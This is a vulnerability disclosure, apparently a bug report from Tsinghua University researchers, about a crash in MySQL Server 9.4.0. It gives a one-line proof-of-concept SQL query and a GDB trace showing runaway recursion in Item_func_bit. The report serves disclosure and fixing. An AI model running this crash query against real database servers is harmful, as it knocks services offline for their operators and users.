Hi, I found a potential security bug recently in the latest release version of MySQL server which crashes the server. The detail is as follow.

Description:

MySQL server 9.4.0 crashes at Item_func_bit::val_int

Server Version:
MySQL Server 9.4.0 (docker)
docker.io/library/mysql:9.4.0
sha256:90a3b642725710b3a8093cd1bdd678f7c618aa38ea33afd4d5e5fca21c0b88b0

Reported by:
Jingzhou Fu in WingTecher Lab of Tsinghua University
Zhiyong Wu in WingTecher Lab of Tsinghua University
Jie Liang in WingTecher Lab of Tsinghua University and Beihang University (email: liangjie.mailbox.cn@gmail.com)
Qifan Liu in WingTecher Lab of Tsinghua University and Beihang University (email: imchifan@buaa.edu.cn)

OS version and name:
Ubuntu 20.04.2 LTS (Focal Fossa)
Linux 5.4.195-1-pve #1 SMP PVE 5.4.195-1 (Wed, 13 Jul 2022 13:19:46 +0200) x86_64 x86_64 x86_64 GNU/Linux

PoC:
SELECT (WITH x(x) AS (SELECT 1 UNION SELECT 1) SELECT AVG(10) OVER (ROWS BETWEEN 1 PRECEDING AND 1 PRECEDING) IN (SELECT 10 INTERSECT SELECT AVG('0') ^ x) FROM x);

GDB Trace:
```
#0  0x0000000000eb4a5c in Item_func_bit::val_int() ()
#1  0x0000000000e38003 in Item_ref::val_int() ()
#2  0x0000000000e94201 in long long Item_func_bit_two_param::eval_int_op<std::bit_xor<unsigned long long> >(std::bit_xor<unsigned long long>) ()
#3  0x0000000000e38003 in Item_ref::val_int() ()
#4  0x0000000000e94201 in long long Item_func_bit_two_param::eval_int_op<std::bit_xor<unsigned long long> >(std::bit_xor<unsigned long long>) ()
...
#32267 0x0000000000e38003 in Item_ref::val_int() ()
#32268 0x0000000000e94201 in long long Item_func_bit_two_param::eval_int_op<std::bit_xor<unsigned long long> >(std::bit_xor<unsigned long long>) ()
#32269 0x0000000000e60f84 in Item::save_in_field_inner(Field*, bool) ()
#32270 0x0000000000b361a5 in copy_funcs(Temp_table_param*, THD const*, Copy_func_type) ()
#32271 0x00000000010fc82b in (anonymous namespace)::MaterializeIterator<(anonymous namespace)::DummyIteratorProfiler>::MaterializeOperand(materialize_iterator::Operand const&, unsigned long long*) ()
#32272 0x00000000010fd629 in (anonymous namespace)::MaterializeIterator<(anonymous namespace)::DummyIteratorProfiler>::Init() ()
#32273 0x000000000109cbfa in LimitOffsetIterator::Init() ()
#32274 0x0000000000c63f87 in Query_expression::ExecuteIteratorQuery(THD*) ()
#32275 0x0000000000c643aa in Query_expression::execute(THD*) ()
#32276 0x0000000000f10e3f in Item_subselect::exec(THD*) ()
#32277 0x0000000000efb29d in Item_in_subselect::val_bool_naked() ()
#32278 0x0000000000e5d2f8 in Item_in_optimizer::val_int() ()
#32279 0x0000000000e60f84 in Item::save_in_field_inner(Field*, bool) ()
#32280 0x0000000000b361a5 in copy_funcs(Temp_table_param*, THD const*, Copy_func_type) ()
#32281 0x00000000010e8c39 in BufferingWindowIterator::ReadBufferedRow(bool) ()
#32282 0x00000000010e9dfe in BufferingWindowIterator::Read() ()
#32283 0x0000000000c64000 in Query_expression::ExecuteIteratorQuery(THD*) ()
#32284 0x0000000000c643aa in Query_expression::execute(THD*) ()
#32285 0x0000000000f10e3f in Item_subselect::exec(THD*) ()
#32286 0x0000000000ef1edf in Item_singlerow_subselect::val_int() ()
#32287 0x0000000000e38a9f in Item::send(Protocol*, String*) ()
#32288 0x0000000000af9772 in THD::send_result_set_row(mem_root_deque<Item*> const&) ()
#32289 0x0000000001026b53 in Query_result_send::send_data(THD*, mem_root_deque<Item*> const&) ()
#32290 0x0000000000c63fe3 in Query_expression::ExecuteIteratorQuery(THD*) ()
#32291 0x0000000000c643aa in Query_expression::execute(THD*) ()
#32292 0x0000000000bf5f53 in Sql_cmd_dml::execute_inner(THD*) ()
#32293 0x0000000000bf475f in Sql_cmd_dml::execute(THD*) ()
#32294 0x0000000000baf70a in mysql_execute_command(THD*, bool) ()
#32295 0x0000000000bb32ef in dispatch_sql_command(THD*, Parser_state*, bool) ()
#32296 0x0000000000bb541a in dispatch_command(THD*, COM_DATA const*, enum_server_command) ()
#32297 0x0000000000bb61c9 in do_command(THD*) ()
#32298 0x0000000000ced6ef in handle_connection ()
#32299 0x0000000001df4532 in pfs_spawn_thread ()
#32300 0x000075a4b15521aa in start_thread () from target:/lib64/libc.so.6
#32301 0x000075a4b15d65b4 in clone () from target:/lib64/libc.so.6
```